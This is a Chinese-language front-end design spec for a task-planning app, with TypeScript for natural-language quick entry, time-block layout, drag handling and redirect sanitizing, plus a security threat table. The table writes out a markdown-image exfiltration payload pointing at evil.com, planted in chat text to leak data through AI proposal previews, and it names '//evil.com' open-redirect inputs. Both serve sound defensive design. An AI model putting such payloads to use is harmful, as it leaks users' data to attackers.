| `1` / `2` / `3` / `4` | `/editor` 非输入态 | 切换 `今日时间块` / `清单与分诊` / `四象限矩阵` / `看板流` | 同上 |
| `Ctrl/Cmd + Z` | `/editor` 非输入态 | 调用 `/history/undo` 因果安全撤销本人上一步 `L1/L2` 操作 | 输入框聚焦时保留浏览器原生文本撤销 |
| `Ctrl/Cmd + Shift + Z` | `/editor` 非输入态 | 调用 `/history/redo` 重做本人刚撤销的操作 | 同上 |
| `Alt + A` | `/editor` 全局 | 展开 / 收起右侧 `380px` `Tokeny AI 助手` 面板 | 与顶栏 `AI 助手` 按钮状态严格双向同步 |
| `Alt + P` | `/editor` 全局 | 一键开启 / 关闭投屏隐私打码模式（模糊全部 `private` 标题） | 状态同步持久化至 `tkg:u:${userId}:ws_prefs` |
| `Escape` | 全局最高优 | 若正在拖拽时间块则立即取消归位；否则依次关闭右键菜单 / 下拉菜单 / Modal | 零残留 `pointercapture` |
| **任务右键菜单** | 四视图任意任务卡 | `排入今日空闲时段` · `开始 25m 专注` · `AI 拆解微步骤` · `改优先级 (P0-P3)` · `移至清单...` · `归档` | `viewer` 隐藏全部写菜单；序格只读任务（`remote_summary_readonly`）禁用状态改写与归档并显示 `在序格中打开 ↗` |

---

## 6. 核心流程与算法

### 6.1 与 `D03` 100% 同构的零回溯 DFA 双语快录实时染色算法（`< 1 ms`）

本算法与后端 `internal/domain/sched.QuickParse`（`D03` §5.1.2 & §6.1）保持 **100% 语义与边界同构**：
- **Token 类型枚举完全一致**：`'datetime' | 'duration' | 'priority' | 'tag' | 'assignee' | 'recurrence'`；
- **四象限优先级精确映射**：`!重要紧急 / !紧急重要 / !p0 -> 'p0'`（重要且紧急），`!重要 / !高优 / !p1 -> 'p1'`（重要不紧急），**`!紧急 / !p2 -> 'p2'`（紧急不重要）**，`!低优 / !p3 -> 'p3'`；
- **耗时范围对齐 `5..1440` 分钟**（支持 `~45m`、`~1.5h`、`~90min`、`~2小时`、`~半小时`、`~1h30m`）；
- **中文无空格连续日期时刻与周期最长前缀匹配**（如 `下周三下午3点半跟法务过合同` 无需空格即可从词首切出 `下周三下午3点半` 并保留纯净标题 `跟法务过合同`），且引导符 `! / ~ / # / @` 严格校验空白或标点前驱边界（排除邮箱 `a@b.com` 误匹配）：

```typescript
// web/src/interaction/quickLexer.ts
export type QuickTokenKind = 'datetime' | 'duration' | 'priority' | 'tag' | 'assignee' | 'recurrence';

export interface QuickTokenSpan {
  start: number;       // UTF-16 起始偏移
  end: number;         // UTF-16 结束偏移
  kind: QuickTokenKind;
  raw: string;
  normalizedLabel: string;
}

export interface QuickParsePreview {
  cleanTitle: string;
  spans: QuickTokenSpan[];
  dueYmd: number | null;
  dueTick: number | null;
  estimateMin: number | null;
  priority: 'p0' | 'p1' | 'p2' | 'p3' | null;
  tags: string[];
  assigneeHint: string | null;
  recurrenceHint: string | null;
  truncated: boolean;
}

const MAX_QUICK_INPUT_CHARS = 2000;

// 严格对齐 D03 四象限优先级语义 (!紧急 = 紧急不重要 p2; !重要 = 重要不紧急 p1; !重要紧急 = p0)
const PRIORITY_PREFIXES: ReadonlyArray<[string, 'p0' | 'p1' | 'p2' | 'p3']> = [
  ['重要紧急', 'p0'], ['紧急重要', 'p0'], ['最高', 'p0'], ['p0', 'p0'],
  ['重要', 'p1'], ['高优', 'p1'], ['high', 'p1'], ['p1', 'p1'],
  ['紧急', 'p2'], ['中优', 'p2'], ['urgent', 'p2'], ['p2', 'p2'],
  ['低优', 'p3'], ['常规', 'p3'], ['low', 'p3'], ['p3', 'p3'],
];

// 按长度降序排列确保最长前缀一步命中（无回溯）
const RECURRENCE_PREFIXES: ReadonlyArray<[string, string]> = [
  ['每月最后一个工作日', '月末工作日循环'],
  ['每个法定工作日', '法定工作日循环'],
  ['每个工作日', '法定工作日循环'],
  ['every weekday', '法定工作日循环'],
  ['每周一', '每周一循环'], ['每周二', '每周二循环'], ['每周三', '每周三循环'],
  ['每周四', '每周四循环'], ['每周五', '每周五循环'], ['每周六', '每周六循环'], ['每周日', '每周日循环'],
  ['每月1号', '每月1日循环'], ['每月1日', '每月1日循环'], ['每天', '每日循环'], ['每日', '每日循环'],
];

function isBoundaryChar(ch: string | undefined): boolean {
  if (!ch) return true;
  return ch === ' ' || ch === '\t' || '，。、；：（）()【】[]'.includes(ch);
}

function isTokenTerminator(ch: string | undefined): boolean {
  return !ch || ch === ' ' || ch === '\t' || '，。、；：'.includes(ch);
}

export function tokenizeQuickInput(rawInput: string, refYmd: number, refWeekdayMon1To7: number): QuickParsePreview {
  const truncated = rawInput.length > MAX_QUICK_INPUT_CHARS;
  const src = truncated ? rawInput.slice(0, MAX_QUICK_INPUT_CHARS) : rawInput;
  const spans: QuickTokenSpan[] = [];
  const tags: string[] = [];
  let dueYmd: number | null = null;
  let dueTick: number | null = null;
  let estimateMin: number | null = null;
  let priority: 'p0' | 'p1' | 'p2' | 'p3' | null = null;
  let assigneeHint: string | null = null;
  let recurrenceHint: string | null = null;

  const n = src.length;
  let pos = 0;

  while (pos < n && spans.length < 16) {
    const ch = src[pos];
    if (ch === ' ' || ch === '\t') {
      pos++;
      continue;
    }
    const prevCh = pos > 0 ? src[pos - 1] : undefined;
    const atBoundary = isBoundaryChar(prevCh);

    // 1. 词首显式引导符 (!, ~, #, @) — 要求前驱为空白或标点边界，防止误切 user@domain.com
    if (atBoundary && (ch === '!' || ch === '！')) {
      const hit = scanPriorityAt(src, pos + 1);
      if (hit) {
        priority = hit.prio;
        spans.push({ start: pos, end: hit.end, kind: 'priority', raw: src.slice(pos, hit.end), normalizedLabel: hit.prio.toUpperCase() });
        pos = hit.end;
        continue;
      }
    }
    if (atBoundary && (ch === '~' || ch === '～')) {
      const hit = scanDurationAt(src, pos + 1);
      if (hit) {
        estimateMin = Math.max(5, Math.min(1440, hit.mins));
        spans.push({ start: pos, end: hit.end, kind: 'duration', raw: src.slice(pos, hit.end), normalizedLabel: `${estimateMin}m` });
        pos = hit.end;
        continue;
      }
    }
    if (atBoundary && (ch === '#' || ch === '＃')) {
      let end = pos + 1;
      while (end < n && !isTokenTerminator(src[end]) && !'!！~～#＃@＠'.includes(src[end])) end++;
      const tagVal = src.slice(pos + 1, end);
      if (tagVal.length >= 1 && tagVal.length <= 24 && tags.length < 8) {
        if (!tags.includes(tagVal)) tags.push(tagVal);
        spans.push({ start: pos, end, kind: 'tag', raw: src.slice(pos, end), normalizedLabel: `#${tagVal}` });
        pos = end;
        continue;
      }
    }
    if (atBoundary && (ch === '@' || ch === '＠')) {
      let end = pos + 1;
      while (end < n && !isTokenTerminator(src[end]) && !'!！~～#＃@＠'.includes(src[end])) end++;
      const userVal = src.slice(pos + 1, end);
      if (userVal.length >= 1 && userVal.length <= 24 && assigneeHint === null) {
        assigneeHint = userVal;
        spans.push({ start: pos, end, kind: 'assignee', raw: src.slice(pos, end), normalizedLabel: `@${userVal}` });
        pos = end;
        continue;
      }
    }

    // 2. 周期口令最长前缀匹配（支持中文无空格连写）
    if (recurrenceHint === null) {
      const lowerRest = src.slice(pos, pos + 16).toLowerCase();
      const rec = RECURRENCE_PREFIXES.find(([kw]) => lowerRest.startsWith(kw));
      if (rec) {
        const end = pos + rec[0].length;
        recurrenceHint = rec[1];
        spans.push({ start: pos, end, kind: 'recurrence', raw: src.slice(pos, end), normalizedLabel: rec[1] });
        pos = end;
        continue;
      }
    }

    // 3. 中文无空格相对日期 + 时段 + 时刻单向槽位机（如 "下周三下午3点半跟法务..."）
    if (dueYmd === null && dueTick === null) {
      const dt = scanChineseDateTimePrefix(src, pos, refYmd, refWeekdayMon1To7);
      if (dt) {
        dueYmd = dt.ymd;
        dueTick = dt.tick;
        spans.push({ start: pos, end: dt.end, kind: 'datetime', raw: src.slice(pos, dt.end), normalizedLabel: src.slice(pos, dt.end) });
        pos = dt.end;
        continue;
      }
    }

    pos++;
  }

  // 线性拼接纯净标题；若用户仅输入日期词无其他正文，保留日期词防空标题
  const cleanParts: string[] = [];
  let cursor = 0;
  for (const sp of spans) {
    if (sp.start > cursor) cleanParts.push(src.slice(cursor, sp.start));
    cursor = sp.end;
  }
  if (cursor < src.length) cleanParts.push(src.slice(cursor));
  let cleanTitle = cleanParts.join(' ').replace(/\s+/g, ' ').trim();
  if (!cleanTitle) {
    const dtSpan = spans.find((s) => s.kind === 'datetime');
    cleanTitle = dtSpan ? dtSpan.raw : '';
  }

  return { cleanTitle, spans, dueYmd, dueTick, estimateMin, priority, tags, assigneeHint, recurrenceHint, truncated };
}

function scanPriorityAt(src: string, start: number): { prio: 'p0' | 'p1' | 'p2' | 'p3'; end: number } | null {
  const slice = src.slice(start, start + 8).toLowerCase();
  for (const [kw, prio] of PRIORITY_PREFIXES) {
    if (slice.startsWith(kw)) {
      const end = start + kw.length;
      if (kw[0] <= 'z' && end < src.length && /[a-z0-9]/i.test(src[end])) continue;
      return { prio, end };
    }
  }
  return null;
}

function scanDurationAt(src: string, start: number): { mins: number; end: number } | null {
  if (src.startsWith('半小时', start)) return { mins: 30, end: start + 3 };
  let p = start;
  while (p < src.length && ((src[p] >= '0' && src[p] <= '9') || src[p] === '.')) p++;
  if (p === start || p - start > 6) return null;
  const num1 = Number(src.slice(start, p));
  if (!Number.isFinite(num1) || num1 <= 0) return null;

  const tail = src.slice(p, p + 8).toLowerCase();
  if (tail.startsWith('小时') || tail.startsWith('h')) {
    let end = p + (tail.startsWith('小时') ? 2 : 1);
    let total = Math.round(num1 * 60);
    // 支持复合时长 ~1h30m
    let p2 = end;
    while (p2 < src.length && src[p2] >= '0' && src[p2] <= '9') p2++;
    if (p2 > end && (src[p2] === 'm' || src[p2] === 'M' || src.startsWith('分钟', p2))) {
      total += Number(src.slice(end, p2));
      end = p2 + (src.startsWith('分钟', p2) ? 2 : 1);
    }
    return { mins: total, end };
  }
  if (tail.startsWith('min')) return { mins: Math.round(num1), end: p + 3 };
  if (tail.startsWith('分钟')) return { mins: Math.round(num1), end: p + 2 };
  if (tail.startsWith('m')) return { mins: Math.round(num1), end: p + 1 };
  return null;
}

const WEEKDAY_CHAR_TO_MON1: Record<string, number> = {
  '一': 1, '二': 2, '三': 3, '四': 4, '五': 5, '六': 6, '日': 7, '天': 7,
};

function scanChineseDateTimePrefix(
  src: string,
  pos: number,
  refYmd: number,
  refWd: number
): { ymd: number | null; tick: number | null; end: number } | null {
  let p = pos;
  let dayDelta: number | null = null;
  let defaultPeriodTick: number | null = null;

  // 槽位 1：相对日或自然周（周一=1..周日=7）
  if (src.startsWith('明早', p)) { dayDelta = 1; defaultPeriodTick = 36; p += 2; }
  else if (src.startsWith('明晚', p)) { dayDelta = 1; defaultPeriodTick = 80; p += 2; }
  else if (src.startsWith('今晚', p)) { dayDelta = 0; defaultPeriodTick = 80; p += 2; }
  else if (src.startsWith('今天', p) || src.startsWith('今日', p)) { dayDelta = 0; p += 2; }
  else if (src.startsWith('明天', p) || src.startsWith('明日', p)) { dayDelta = 1; p += 2; }
  else if (src.startsWith('大后天', p)) { dayDelta = 3; p += 3; }
  else if (src.startsWith('后天', p)) { dayDelta = 2; p += 2; }
  else if ((src.startsWith('下周', p) || src.startsWith('下星期', p))) {
    const preLen = src.startsWith('下星期', p) ? 3 : 2;
    const wd = WEEKDAY_CHAR_TO_MON1[src[p + preLen]];
    if (wd) { dayDelta = (7 - refWd) + wd; p += preLen + 1; }
  } else if ((src.startsWith('本周', p) || src.startsWith('这周', p) || src.startsWith('周', p))) {
    const preLen = src.startsWith('周', p) ? 1 : 2;
    const wd = WEEKDAY_CHAR_TO_MON1[src[p + preLen]];
    if (wd) {
      const diff = wd - refWd;
      dayDelta = diff >= 0 ? diff : diff + 7;
      p += preLen + 1;
    }
  }

  // 槽位 2：时段词 (上午/早上/中午/下午/晚上/凌晨)
  let period: 'am' | 'noon' | 'pm' | 'dawn' | null = null;
  if (src.startsWith('下午', p) || src.startsWith('晚上', p)) { period = 'pm'; p += 2; }
  else if (src.startsWith('上午', p) || src.startsWith('早上', p)) { period = 'am'; p += 2; }
  else if (src.startsWith('中午', p)) { period = 'noon'; p += 2; }
  else if (src.startsWith('凌晨', p)) { period = 'dawn'; p += 2; }

  // 槽位 3：精确时刻 HH:mm 或 H点(半|MM分)
  let tick: number | null = defaultPeriodTick;
  let dEnd = p;
  while (dEnd < src.length && src[dEnd] >= '0' && src[dEnd] <= '9') dEnd++;
  if (dEnd > p && dEnd - p <= 2) {
    const hhRaw = Number(src.slice(p, dEnd));
    if (src[dEnd] === ':' && dEnd + 3 <= src.length && /[0-5][0-9]/.test(src.slice(dEnd + 1, dEnd + 3))) {
      const mm = Number(src.slice(dEnd + 1, dEnd + 3));
      if (hhRaw <= 23) {
        tick = resolveHourToTick(hhRaw, mm, period);
        p = dEnd + 3;
      }
    } else if (src[dEnd] === '点' && hhRaw <= 23) {
      p = dEnd + 1;
      let mm = 0;
      if (src[p] === '半') { mm = 30; p += 1; }
      else {
        let mEnd = p;
        while (mEnd < src.length && src[mEnd] >= '0' && src[mEnd] <= '9') mEnd++;
        if (mEnd > p && mEnd - p <= 2 && src[mEnd] === '分') {
          mm = Math.min(59, Number(src.slice(p, mEnd)));
          p = mEnd + 1;
        }
      }
      tick = resolveHourToTick(hhRaw, mm, period);
    }
  }

  if (p === pos || (dayDelta === null && tick === null)) return null;
  const ymd = dayDelta !== null ? addDaysYmd(refYmd, dayDelta) : (tick !== null ? refYmd : null);
  return { ymd, tick, end: p };
}

function resolveHourToTick(hh: number, mm: number, period: 'am' | 'noon' | 'pm' | 'dawn' | null): number {
  let h24 = hh;
  // 严格对齐 D03 §6.1.3 防二次偏移规则：下午15:30 保持 15:30；中午12点保持 12:00；凌晨12点归一 00:00
  if (period === 'pm' && h24 >= 1 && h24 <= 11) h24 += 12;
  else if (period === 'dawn' && h24 === 12) h24 = 0;
  return Math.min(95, h24 * 4 + Math.floor(mm / 15));
}

function addDaysYmd(ymd: number, deltaDays: number): number {
  const y = Math.floor(ymd / 10000);
  const m = Math.floor((ymd % 10000) / 100) - 1;
  const d = ymd % 100;
  const dt = new Date(Date.UTC(y, m, d + deltaDays));
  return dt.getUTCFullYear() * 10000 + (dt.getUTCMonth() + 1) * 100 + dt.getUTCDate();
}
```

### 6.2 `15m` 时间块重叠分栏、跨日列命中、待排池新建与 `viewer` 只读禁拖算法

```typescript
// web/src/interaction/overlapLayout.ts
import type { TimeblockVM } from '../types/store';

export interface PositionedTimeblock extends TimeblockVM {
  colIndex: number;
  totalCols: number;
  topPx: number;
  heightPx: number;
}

/** 单日时间块冲突自动并列分栏算法：O(K log K)，单日 K <= 96，实测 < 0.05 ms */
export function layoutDayTimeblocks(
  blocks: readonly TimeblockVM[],
  slotHeightPx: number
): PositionedTimeblock[] {
  if (blocks.length === 0) return [];
  const sorted = [...blocks].sort((a, b) =>
    a.startTick !== b.startTick ? a.startTick - b.startTick : b.endTick - a.endTick
  );

  const result: PositionedTimeblock[] = [];
  let cluster: TimeblockVM[] = [];
  let clusterMaxEnd = -1;

  const flushCluster = (items: TimeblockVM[]) => {
    if (items.length === 0) return;
    const colEndTicks: number[] = [];
    const assignedCol: number[] = new Array(items.length);

    for (let i = 0; i < items.length; i++) {
      const blk = items[i];
      let placedCol = -1;
      for (let c = 0; c < colEndTicks.length; c++) {
        if (colEndTicks[c] <= blk.startTick) {
          placedCol = c;
          colEndTicks[c] = blk.endTick;
          break;
        }
      }
      if (placedCol === -1) {
        placedCol = colEndTicks.length;
        colEndTicks.push(blk.endTick);
      }
      assignedCol[i] = placedCol;
    }

    const totalCols = colEndTicks.length;
    for (let i = 0; i < items.length; i++) {
      const blk = items[i];
      result.push({
        ...blk,
        colIndex: assignedCol[i],
        totalCols,
        topPx: blk.startTick * slotHeightPx,
        heightPx: Math.max(1, blk.endTick - blk.startTick) * slotHeightPx,
      });
    }
  };

  for (const blk of sorted) {
    if (cluster.length > 0 && blk.startTick >= clusterMaxEnd) {
      flushCluster(cluster);
      cluster = [];
      clusterMaxEnd = -1;
    }
    cluster.push(blk);
    if (blk.endTick > clusterMaxEnd) clusterMaxEnd = blk.endTick;
  }
  flushCluster(cluster);
  return result;
}
```

```typescript
// web/src/interaction/useTimeboxPointerDrag.ts — 跨日列 clientX 映射、待排池新建与 viewer 只读禁拖
import type { WorkspaceRole } from '../types/store';

export const DRAG_ACTIVATION_THRESHOLD_PX = 8;
export const TICKS_PER_DAY = 96;

export type DragGestureSource =
  | { kind: 'existing_block'; blockId: string; mode: 'move' | 'resize_top' | 'resize_bottom'; origDayYmd: number; origStartTick: number; origEndTick: number; isLocked: boolean }
  | { kind: 'unscheduled_task'; taskId: string; estimateMin: number };

export function canStartTimeboxDrag(role: WorkspaceRole, src: DragGestureSource): boolean {
  if (role === 'viewer') return false; // 只读访客物理禁拖
  if (src.kind === 'existing_block' && src.isLocked) return false; // 锁定日程锚点禁拖
  return true;
}

/**
 * 支持单日与 7 日周视图网格的二维坐标命中计算：
 * - 水平方向 clientX -> targetDayYmd（跨日列移动或从左侧待排池跨入时间轴）
 * - 垂直方向 clientY -> 15m 整数刻度 [startTick, endTick]
 */
export function resolveGridDropSlot(
  gesture: DragGestureSource,
  pointerClientX: number,
  pointerClientY: number,
  originClientY: number,
  gridRect: DOMRect,
  gridScrollTop: number,
  visibleDayYmds: readonly number[], // 单日视图长度=1，周视图长度=7
  slotHeightPx: number
): { targetDayYmd: number; startTick: number; endTick: number } | null {
  if (visibleDayYmds.length === 0 || gridRect.width <= 0) return null;

  // 1. 待排池新建时必须真正拖入右侧时间轴网格区域内才生效（落在左侧待排池内松手视为取消）
  if (gesture.kind === 'unscheduled_task') {
    if (pointerClientX < gridRect.left || pointerClientX > gridRect.right) return null;
    const colWidth = gridRect.width / visibleDayYmds.length;
    const colIdx = Math.max(0, Math.min(visibleDayYmds.length - 1, Math.floor((pointerClientX - gridRect.left) / colWidth)));
    const durationTicks = Math.max(1, Math.min(16, Math.ceil((gesture.estimateMin || 30) / 15)));
    const relY = pointerClientY - gridRect.top + gridScrollTop;
    const rawStart = Math.round(relY / slotHeightPx) - Math.floor(durationTicks / 2);
    const startTick = Math.max(0, Math.min(TICKS_PER_DAY - durationTicks, rawStart));
    return { targetDayYmd: visibleDayYmds[colIdx], startTick, endTick: startTick + durationTicks };
  }

  // 2. 已有时间块的边缘拉伸（锁定在原所属日期列 origDayYmd）或跨日平移
  const deltaTicks = Math.round((pointerClientY - originClientY) / slotHeightPx);
  if (gesture.mode === 'resize_top') {
    const startTick = Math.max(0, Math.min(gesture.origEndTick - 1, gesture.origStartTick + deltaTicks));
    return { targetDayYmd: gesture.origDayYmd, startTick, endTick: gesture.origEndTick };
  }
  if (gesture.mode === 'resize_bottom') {
    const endTick = Math.max(gesture.origStartTick + 1, Math.min(TICKS_PER_DAY, gesture.origEndTick + deltaTicks));
    return { targetDayYmd: gesture.origDayYmd, startTick: gesture.origStartTick, endTick };
  }

  // move：支持周视图横向跨列改期
  const colWidth = gridRect.width / visibleDayYmds.length;
  const colIdx = Math.max(0, Math.min(visibleDayYmds.length - 1, Math.floor((pointerClientX - gridRect.left) / colWidth)));
  const duration = Math.max(1, gesture.origEndTick - gesture.origStartTick);
  const startTick = Math.max(0, Math.min(TICKS_PER_DAY - duration, gesture.origStartTick + deltaTicks));
  return { targetDayYmd: visibleDayYmds[colIdx], startTick, endTick: startTick + duration };
}
```

- **松手提交与服务端因果撤销闭环**：
  - `gesture.kind === 'existing_block'` 且 `(targetDayYmd !== origDayYmd || startTick !== origStartTick || endTick !== origEndTick)`：乐观更新本地 Store，发送 **1 次** `PATCH /api/v1/workspaces/${wspId}/timeblocks/${blockId}`；
  - `gesture.kind === 'unscheduled_task'` 且 `slot !== null`：发送 **1 次** `POST /api/v1/workspaces/${wspId}/timeblocks`；
  - 服务端成功返回最新十进制 `hlcStr` 后，写入 `store.undoTopHlcStr = res.hlcStr; store.canUndo = true`，后续按 `Ctrl+Z` 一步直调 `POST .../history/undo` 即可无损撤回本次平移或新建。

### 6.3 合成邮箱脱敏、三模 UI 裁剪与站内 `next` 白名单校验算法

```typescript
// web/src/utils/accountFormat.ts
const SYNTHETIC_SSO_DOMAIN = '@sso.tokeny.local';

export function formatDisplayEmail(rawEmail: string | null | undefined): string {
  const trimmed = (rawEmail ?? '').trim();
  if (!trimmed || trimmed.toLowerCase().endsWith(SYNTHETIC_SSO_DOMAIN)) {
    return 'Tokeny 统一账号';
  }
  return trimmed;
}

// web/src/utils/runtimeGuard.ts
import type { RuntimeMode } from '../types/store';

const SAFE_PATH_RE = /^\/(workspace|editor(\/[A-Za-z0-9_-]{1,36})?)?$/;
const ALLOWED_NEXT_PARAMS = new Set(['tpl', 'workspaceId', 'proposalId', 'view']);
const SAFE_PARAM_VAL_RE = /^[A-Za-z0-9_-]{1,36}$/;

/**
 * 校验并净化 SSO 登录后回跳的站内 next 地址：
 * 既严防 //evil.com 开放重定向，又完整保留模板启用 (?tpl=) 与 MCP 提案审阅 (?workspaceId=&proposalId=) 深链！
 */
export function sanitizeInternalNextUrl(rawNext: string | null | undefined): string {
  if (!rawNext || !rawNext.startsWith('/') || rawNext.startsWith('//') || rawNext.includes('\\')) {
    return '/workspace';
  }
  try {
    const parsed = new URL(rawNext, 'https://taskgrid.local');
    if (!SAFE_PATH_RE.test(parsed.pathname)) return '/workspace';
    const cleanParams = new URLSearchParams();
    for (const [k, v] of parsed.searchParams.entries()) {
      if (ALLOWED_NEXT_PARAMS.has(k) && SAFE_PARAM_VAL_RE.test(v)) {
        cleanParams.set(k, v);
      }
    }
    const qs = cleanParams.toString();
    return qs ? `${parsed.pathname}?${qs}` : parsed.pathname || '/workspace';
  } catch {
    return '/workspace';
  }
}

export function deriveUiFeatureFlags(mode: RuntimeMode, ssoEnabled: boolean) {
  const isStandaloneLocal = mode === 'standalone' && !ssoEnabled;
  return {
    allowLocalPasswordAuth: isStandaloneLocal,
    allowByokConfigUI: isStandaloneLocal,
    allowSqlitePathDisplay: isStandaloneLocal,
    allowLocalhostBridgeProbe: false, // 全模式严禁前端自动探测 127.0.0.1
    showOpenSourceLicenseBadge: isStandaloneLocal,
    showEnterpriseOffboardingWizard: mode === 'enterprise' || isStandaloneLocal,
  };
}
```

### 6.4 四视图全虚拟化、`1280×720` 窄屏自适应与 `402` 草稿恢复流程
1. **四视图全虚拟化架构（彻底消除大空间 DOM 膨胀与动态行高重叠）**：
   - **视图 2（`ListTriageView`）扁平同高虚拟序列**：将分组标题（`36px`）、任务主行（`40px`）以及所有已展开任务的 `ChecklistItem`（每项拆为独立 `36px` `checklist_subrow` 子行）压平为一维 `ListVirtualRow[]`，利用精确前缀高度数组 `prefixOffsets: Float64Array` 在 `O(log N)` 内二分定位可视区首尾行，上下预留 `6` 行 Overscan，确保同时展开数十个含 50 条微步骤的任务也 **0 像素重叠、DOM 行数恒 `< 80`**；
   - **视图 1 待排池、视图 3 四象限、视图 4 看板流**：每个纵向滚动容器当条目数 **`> 80`** 时自动激活定高（`68px` 紧凑卡片）虚拟滚动窗口，`2,000` 任务极端集中在单个泳道时滚动帧率依然保持 `60 FPS`。
2. **`1280×720` 窄屏零溢出自适应**：
   - 顶栏通过 `maxWidth: 88px` 昵称、`maxWidth: 112px` 标题输入框与紧凑四视图胶囊（`时间块 | 清单 | 四象限 | 看板`）将总内容宽锁死在 `≤ 1190px`；
   - 在 `< 1360px` 视口下点击展开右侧 `380px` `.tk-ai-panel`（或通过 `?proposalId=prp_...` 深链自动展开）时，自动折叠左侧 `216px` 清单树，保持中央舞台 `≥ 890px` 宽敞操作区。
3. **`402` 截图草稿保留与 `visibilitychange` 无感恢复**：
   - 用户在 `.tk-ai-input-wrap` 粘贴的截图 `File` 与预览 `blob:` URL 保存在 `pendingImages` 状态中；若调用 `POST .../ai/chaos-extract` 返回 HTTP `402` 或 SSE `TKG_AI_INSUFFICIENT_CREDITS`，**绝不调用 `URL.revokeObjectURL`**，文本与截图缩略图原封不动保留；
   - 面板挂载期间监听 `document.addEventListener('visibilitychange')`：当处于 `Locked402` 态且用户从新标签页充值中心切回本页（`document.visibilityState === 'visible'`，节流间隔 `>= 3s`）时，自动调用 `GET /api/v1/ai/quota?workspaceId=${wspId}`，一旦 `availablePoints > 0` 立即更新顶栏 `<TokenyCreditsPill />` 并收起 `402` 琥珀卡，用户直接点「发送」即可提交原草稿。

---

## 7. 权限与安全设计

### 7.1 前端攻击面与硬拦截矩阵

| 攻击面编号 | 威胁场景 | 前端硬防御规则与量化边界 |
| :---: | :--- | :--- |
| **SEC-UI-01** | **任务标题 / 备注 / AI 提案 Markdown DOM XSS 与外部图片数据外带（Exfiltration）** | 全仓禁用未净化 `dangerouslySetInnerHTML`；`safeMarkdown.ts` 仅支持纯文本段落、列表、行内代码与 `https:/http:/mailto:` 链接（强制 `rel="noopener noreferrer"`），**物理禁用并剥离 Markdown 图片语法 `![alt](url)`**（防止攻击者在群聊文本植入 `![x](https://evil.com/leak?data=...)` 借提案预览发起隐蔽 GET 外带！），配套严格 CSP `img-src 'self' blob: data: https://cdn.tokeny-ai.com`。 |
| **SEC-UI-02** | **跨站请求伪造（CSRF）与 `localStorage` 跨账号串号** | `csrfToken` 仅存 JS 内存并通过 `apiClient.ts` 对全量非 `GET/HEAD/OPTIONS` 请求注入 `X-CSRF-Token`；`userScopedStorage.ts` 物理拒绝无 `tkg:u:${userId}:` 前缀的键；登出或 `401` 时清空内存 Store 与 `csrfToken`。 |
| **SEC-UI-03** | **拖拽误操作将个人私密事项（`private`）静默公开到团队清单（`team`）** | 跨边界移动 `private -> team` 在发网前 100% 阻断并弹出 `.tk-modal-backdrop > .tk-modal-card` 确认框；确认后必须调用专用 `POST .../tasks/{taskId}/publish-to-team`。 |
| **SEC-UI-04** | **投屏开会时团队成员旁观看到屏幕上的个人私密备忘** | `工具 ▾` 及快捷键 `Alt + P` 提供 **「投屏隐私打码」** 开关：开启后所有 `visibility === 'private'` 的任务与时间块标题立即应用 `filter: blur(5px)` 遮罩。 |
| **SEC-UI-05** | **SSO `next` 参数开放重定向与深链参数注入** | `sanitizeInternalNextUrl` 严格校验路径正则 `^/(workspace\|editor(/[A-Za-z0-9_-]{1,36})?)?$` 且仅放行 `tpl / workspaceId / proposalId / view` 4 个字母数字参数，拒绝一切 `//`、`/\` 或非法参数。 |
| **SEC-UI-06** | **恶意超大图片粘贴打爆内存或泄漏临时 Blob** | 单次最多 `3` 张截图，MIME 仅限 `image/png`、`image/jpeg`、`image/webp`，单张硬上限 **`4,194,304 Bytes` (`4 MiB`)**；**仅在请求 `200` 成功完成、用户点击移除 `×` 或组件卸载时调用 `URL.revokeObjectURL`**（`402` 态保留草稿不误删）。 |
| **SEC-UI-07** | **AI / MCP 越权自动核销与 `L3` 高危误触** | 收到 `event: proposal` 或打开 `?proposalId=prp_...` 深链仅在 `.tk-ai-panel` 展示只读预览卡，必须由真人点击「确认应用」才携 `user_session` + `X-CSRF-Token` 调 `/apply`；`L3` 删空间/离职交接必先换取单次 `tkg_cfm_...` `X-TaskGrid-Confirm-Token`（TTL 180s）。 |

### 7.2 全站 UI 与 16 套 SOP 模板「零底层技术黑话」强制红线清单

严格执行 `Tokeny UI 规范` 铁律 5：**任何底层数据结构、加密算法、性能跑分自夸词与内部架构代号绝对禁止出现在 `web/src/**` 用户可见文案（含 `/` 宣传页 Hero 与角标）及 16 套内置模板标题/描述中**。

- **CI 静态黑话门禁扫描正则（`scripts/check_ui_no_jargon` 命中 `> 0` 即阻断构建）**：
  `/(DFA|ReDoS|uint64|Uint32|位图装箱|HLC|混合逻辑时钟|3-Way\s*Merge|Origin\s*Mutation\s*Ledger|Argon2id|AES-256|HKDF|HMAC-SHA256|safenet|DNS[- ]Pinning|OWASP|Headless\s*Chrome|sfnt|ToUnicode|Confirm-Token|tkg_cfm_|SQLITE_BUSY|utf8mb4_bin|<\s*25\s*[μu]s|<\s*1\.2\s*ms|<=\s*19(\.0)?\s*MiB|即将支持|后端开发中)/i`

| 严禁出现在用户界面、宣传页与模板中的黑话类别 | 面向终端用户的清爽专业表达（标准替换词） |
| :--- | :--- |
| `零回溯 DFA 词法器` / `< 25 μs 解析` / `零 ReDoS` | `自然语言智能快录` / `输入口令自动识别时间与优先级` |
| `2×uint64 位图装箱` / `< 1.2 ms 求解` / `EDF 算法` | `15 分钟时间块排程` / `一键智能排满今日空闲时段` |
| `64-bit HLC 混合逻辑时钟` / `3-Way Merge` / `Origin Mutation Ledger` | `多端自动同步` / `与序格项目进度双向联动` |
| `纯 Go PDF 1.4 矢量引擎` / `sfnt 子集化` / `零 Headless Chrome` | `导出高清每日时间块手账 (PDF)` / `导出团队周执行报告 (PDF)` |
| `AES-256-GCM` / `Argon2id` / `safenet DNS Pinning` / `OWASP 公式转义` | `账号凭证安全托管` / `个人私密空间独立保护` / `安全导出表格` |
| `X-TaskGrid-Confirm-Token` / `L2/L3 门禁` / `(R1)..(R8)` / `即将支持（后端开发中）` | `请确认本次操作` / `确认应用排程建议`（未上线功能严禁画禁用灰卡占位！） |

#### 内置 16 套本土岗位与团队 SOP 行动模板冻结目录（与 `D02` §4.3 100% 逐字同源）

| 保留模板 ID | 适用空间 | 岗位标签 | 模板标题（真实业务 SOP · 0 技术黑话） |
| :--- | :---: | :---: | :--- |
| `tpl_00000000000000000001` | `team` | `财务会计` | 月末财务结账与增值税纳税申报核对清单 |
| `tpl_00000000000000000002` | `team` | `法务合规` | 商务采购与销售合同四审风控检查单 |
| `tpl_00000000000000000003` | `team` | `研发交付` | 生产环境版本上线前验证、灰度与回滚巡检单 |
| `tpl_00000000000000000004` | `team` | `市场运营` | 营销活动上线前全渠道物料、优惠券与客服对齐单 |
